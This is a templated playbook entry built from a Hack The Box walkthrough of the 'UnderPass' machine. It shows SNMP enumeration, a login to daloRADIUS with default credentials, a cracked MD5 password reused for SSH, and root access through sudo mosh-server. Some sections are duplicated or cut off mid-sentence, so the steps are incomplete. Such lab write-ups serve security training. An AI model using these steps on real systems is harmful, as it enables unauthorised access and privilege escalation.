# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2AD7FC22C70A077E`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/UnderPass/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/UnderPass/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Page check Let's continue to enumerate the web-contents of that. But there is nothing found by using dirbuster to find the valid web-content I found the name of service daloradius, by searching about the name, we can get the login page http://{target_ip}/daloradius/app/users/login.php Then I try the default credit admin:admin, but it did not work.Then I continue to check the issues of this service, I found another default credit administrator:radius We can use this credit to login successfully in this page http://underpass.htb/daloradius/app/operators/home-main.php Then we can login to the dashboard By enumerating the pages, I found the password hash of svcMosh 412DD4759978ACFCC81DEAB01B382403, crack this md5 hash, I get underwaterfriends I guess we can use this password to login the ssh. ssh svcMosh@{target_ip} 2, shell as root we just need to make this payload Then we can get

## Concept

1, Recon Page check Let's continue to enumerate the web-contents of that. But there is nothing found by using dirbuster to find the valid web-content I found the name of service daloradius, by searching about the name, we can get the login page http://{target_ip}/daloradius/app/users/login.php Then I try the default credit admin:admin, but it did not work.Then I continue to check the issues of this service, I found another default credit administrator:radius We can use this credit to login successfully in this page http://underpass.htb/daloradius/app/operators/home-main.php Then we can login to the dashboard By enumerating the pages, I found the password hash of svcMosh 412DD4759978ACFCC81DEAB01B382403, crack this md5 hash, I get underwaterfriends I guess we can use this password to login the ssh. ssh svcMosh@{target_ip} 2, shell as root we just need to make this payload Then we can get

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 48:b0:d2:c7:29:26:ae:3d:fb:b7:6b:0f:f5:4d:2a:ea (ECDSA)
|_  256 cb:61:64:b8:1b:1b:b5:ba:b8:45:86:c5:16:bb:e2:a2 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.52 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

UDP 
68/udp  open|filtered dhcpc
137/udp open|filtered netbios-ns
161/udp open          snmp
162/udp open|filtered snmptrap

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
snmpbulkwalk -c public -v2c {target_ip}  
SNMPv2-MIB::sysDescr.0 = STRING: Linux underpass 5.15.0-126-generic #136-Ubuntu SMP Wed Nov 6 10:38:22 UTC 2024 x86_64
SNMPv2-MIB::sysObjectID.0 = OID: NET-SNMP-MIB::netSnmpAgentOIDs.10
DISMAN-EVENT-MIB::sysUpTimeInstance = Timeticks: (156773) 0:26:07.73
SNMPv2-MIB::sysContact.0 = STRING: steve@underpass.htb
SNMPv2-MIB::sysName.0 = STRING: UnDerPass.htb is the only daloradius server in the basin!
SNMPv2-MIB::sysLocation.0 = STRING: Nevada, U.S.A. but not Vegas
SNMPv2-MIB::sysServices.0 = INTEGER: 72
SNMPv2-MIB::sysORLastChange.0 = Timeticks: (1) 0:00:00.01
SNMPv2-MIB::sysORID.1 = OID: SNMP-FRAMEWORK-MIB::snmpFrameworkMIBCompliance
SNMPv2-MIB::sysORID.2 = OID: SNMP-MPD-MIB::snmpMPDCompliance
SNMPv2-MIB::sysORID.3 = OID: SNMP-USER-BASED-SM-MIB::usmMIBCompliance
SNMPv2-MIB::sysORID.4 = OID: SNMPv2-MIB::snmpMIB
SNMPv2-MIB::sysORID.5 = OID: SNMP-VIEW-BASED-ACM-MIB::vacmBasicGroup
SNMPv2-MIB::sysORID.6 = OID: TCP-MIB::tcpMIB
SNMPv2-MIB::sysORID.7 = OID: UDP-MIB::udpMIB
SNMPv2-MIB::sysORID.8 = OID: IP-MIB::ip
SNMPv2-MIB::sysORID.9 = OID: SNMP-NOTIFICATION-MIB::snmpNotifyFullCompliance
SNMPv2-MIB::sysORID.10 = OID: NOTIFICATION-LOG-MIB::notificatio

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Matching Defaults entries for svcMosh on localhost:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User svcMosh may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/bin/mosh-server

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
mosh:
表示启动 mosh 客户端。
mosh 是一种远程登录工具，类似于 ssh，但它使用 UDP 协议，支持断线重连和更流畅的体验。

--server="sudo /usr/bin/mosh-server":
--server 选项指定了 mosh 客户端在目标主机上启动的服务器命令。
通常，mosh 会在目标主机上自动运行默认的 mosh-server 命令。这里，指定使用 sudo 提权来运行 /usr/bin/mosh-server。
即，这条命令会以 sudo 权限在目标主机上启动 mosh-server。

localhost:
指定连接的目标主机为 localhost（本地主机）。
这表明 mosh 将尝试连接到当前机器，而不是远程主机。

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/UnderPass/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/UnderPass/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
